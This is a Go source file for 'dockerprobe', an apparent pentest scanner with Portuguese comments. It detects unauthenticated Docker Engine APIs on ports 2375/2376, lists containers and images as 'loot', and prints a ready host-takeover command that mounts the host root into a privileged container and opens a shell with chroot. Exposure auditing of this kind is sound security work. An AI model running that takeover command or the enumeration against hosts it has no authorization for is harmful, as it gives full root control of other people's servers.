// dockerprobe — API do Docker Engine exposta sem autenticação (2375/2376). Um
// Docker remoto aberto é comprometimento total do host: dá para criar um
// contêiner privilegiado montando / do host. A ferramenta só confirma quando a
// resposta é inequivocamente do Docker (campos ApiVersion/Ping).
package main

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"strconv"
	"strings"
	"time"
)

const (
	toolName     = "dockerprobe"
	agentePadrao = "dockerprobe"
)

type opcoes struct {
	host     string
	porta    int
	esquema  string
	ua       string
	timeout  time.Duration
	insecure bool
}

func uso() {
	fmt.Fprint(os.Stderr, `dockerprobe — API do Docker Engine exposta (2375/2376)

MÉTODO
  Consulta /_ping, /version e /info. Sem -p testa 2375 (http) e 2376 (https).
  Só vira achado (crítico) quando a resposta é do Docker (cabeçalho Api-Version
  ou JSON de /version com ApiVersion). Em seguida lista contêineres/imagens como
  loot — prova do impacto (controle do daemon = root no host).

USO
  dockerprobe -t 172.16.10.10
  dockerprobe -t 10.0.0.5 -p 2375
  dockerprobe -t host -p 2376 -esquema https -k -json

OPÇÕES
  -t         host alvo (obrigatório)
  -p         porta (padrão: tenta 2375 e 2376)
  -esquema   http|https (padrão: http p/ 2375, https p/ 2376)
  -ua        User-Agent (padrão dockerprobe)
  -timeout   timeout por requisição (padrão 8s)
  -k         não valida certificado TLS (2376)
  -json      NDJSON em stdout (ver ../EVENTOS.md)
`)
}

func main() {
	var o opcoes
	flag.Usage = uso
	flag.StringVar(&o.host, "t", "", "host alvo")
	flag.IntVar(&o.porta, "p", 0, "porta (0 = tenta 2375 e 2376)")
	flag.StringVar(&o.esquema, "esquema", "", "http|https")
	flag.StringVar(&o.ua, "ua", agentePadrao, "User-Agent")
	flag.DurationVar(&o.timeout, "timeout", 8*time.Second, "timeout por requisição")
	flag.BoolVar(&o.insecure, "k", false, "não validar certificado TLS")
	jsonFlag := flag.Bool("json", false, "saída NDJSON")
	flag.Parse()
	setupJSON(*jsonFlag)

	if strings.TrimSpace(o.host) == "" {
		uso()
		os.Exit(2)
	}
	inicio := time.Now()
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339), "target": o.host})

	type candidato struct {
		porta   int
		esquema string
	}
	var cands []candidato
	if o.porta != 0 {
		esq := o.esquema
		if esq == "" {
			esq = "http"
			if o.porta == 2376 {
				esq = "https"
			}
		}
		cands = append(cands, candidato{o.porta, esq})
	} else {
		cands = []candidato{{2375, "http"}, {2376, "https"}}
	}

	achou := false
	for _, c := range cands {
		if o.esquema != "" {
			c.esquema = o.esquema
		}
		if provar(&o, c.esquema, c.porta) {
			achou = true
		}
	}

	emit("end", evt{"ok": true, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds()})
	flushJSON()
	if !achou {
		os.Exit(1)
	}
}

func provar(o *opcoes, esquema string, porta int) bool {
	base := fmt.Sprintf("%s://%s", esquema, net.JoinHostPort(o.host, strconv.Itoa(porta)))
	cli := novoCliente(o)

	status, body, hdr, err := get(cli, base+"/version", o)
	if err != nil {
		msg(fmt.Sprintf("%s: %v", base, err))
		return false
	}
	emit("http", evt{"url": base + "/version", "status": status})

	var ver map[string]any
	_ = json.Unmarshal(body, &ver)
	ehDocker := (ver != nil && ver["ApiVersion"] != nil) || hdr.Get("Api-Version") != "" || strings.Contains(hdr.Get("Server"), "Docker")
	if !ehDocker {
		// confirma com /_ping (Docker responde "OK" com cabeçalho Api-Version)
		ps, pb, ph, perr := get(cli, base+"/_ping", o)
		if perr == nil && ps == 200 && (strings.TrimSpace(string(pb)) == "OK" || ph.Get("Api-Version") != "") {
			ehDocker = true
		}
	}
	if !ehDocker {
		return false
	}

	emit("port", evt{"host": o.host, "port": porta, "proto": "tcp", "state": "open", "service": "docker-api"})
	detalhe := fmt.Sprintf("Docker Engine API acessível sem autenticação em %s. ApiVersion=%v, Versão=%v, OS=%v/%v. Controle do daemon = root no host (contêiner privilegiado com / montado).",
		base, ver["ApiVersion"], ver["Version"], ver["Os"], ver["Arch"])
	emit("finding", evt{
		"ftype": "docker-api-exposed", "sev": "crit", "title": "API do Docker Engine exposta sem autenticação",
		"detail": detalhe, "host": o.host, "port": porta, "url": base,
		"cmds": []string{
			fmt.Sprintf("docker -H %s:%d ps", o.host, porta),
			fmt.Sprintf("docker -H %s:%d run -v /:/host --privileged alpine chroot /host sh", o.host, porta),
		},
	})
	if !jsonOut {
		fmt.Printf("[CRIT] Docker API exposta: %s (ApiVersion=%v, %v %v/%v)\n", base, ver["ApiVersion"], ver["Version"], ver["Os"], ver["Arch"])
	}

	// loot: contêineres e imagens como prova do impacto
	if cs, cb, _, cerr := get(cli, base+"/containers/json?all=1", o); cerr == nil && cs == 200 {
		var arr []map[string]any
		if json.Unmarshal(cb, &arr) == nil {
			emit("loot", evt{"key": "docker-containers", "preview": resumoContaineres(arr), "bytes": len(cb)})
			if !jsonOut {
				fmt.Printf("  containers: %d\n", len(arr))
			}
		}
	}
	if is, ib, _, ierr := get(cli, base+"/images/json", o); ierr == nil && is == 200 {
		var arr []map[string]any
		if json.Unmarshal(ib, &arr) == nil {
			emit("loot", evt{"key": "docker-images", "preview": fmt.Sprintf("%d imagens", len(arr)), "bytes": len(ib)})
		}
	}
	return true
}

func resumoContaineres(arr []map[string]any) string {
	var nomes []string
	for i, c := range arr {
		if i >= 10 {
			nomes = append(nomes, "…")
			break
		}
		img, _ := c["Image"].(string)
		st, _ := c["State"].(string)
		nomes = append(nomes, fmt.Sprintf("%s(%s)", img, st))
	}
	return fmt.Sprintf("%d contêiner(es): %s", len(arr), strings.Join(nomes, ", "))
}

func get(cli *http.Client, url string, o *opcoes) (int, []byte, http.Header, error) {
	ctx, cancel := context.WithTimeout(context.Background(), o.timeout)
	defer cancel()
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, url, nil)
	if err != nil {
		return 0, nil, nil, err
	}
	req.Header.Set("User-Agent", o.ua)
	resp, err := cli.Do(req)
	if err != nil {
		return 0, nil, nil, err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return resp.StatusCode, b, resp.Header, nil
}

func novoCliente(o *opcoes) *http.Client {
	tr := &http.Transport{
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: o.insecure},
		Proxy:               http.ProxyFromEnvironment,
		TLSHandshakeTimeout: o.timeout,
	}
	return &http.Client{Transport: tr, Timeout: o.timeout}
}

func msg(s string) {
	if jsonOut {
		emit("log", evt{"msg": s})
	} else {
		fmt.Fprintln(os.Stderr, s)
	}
}
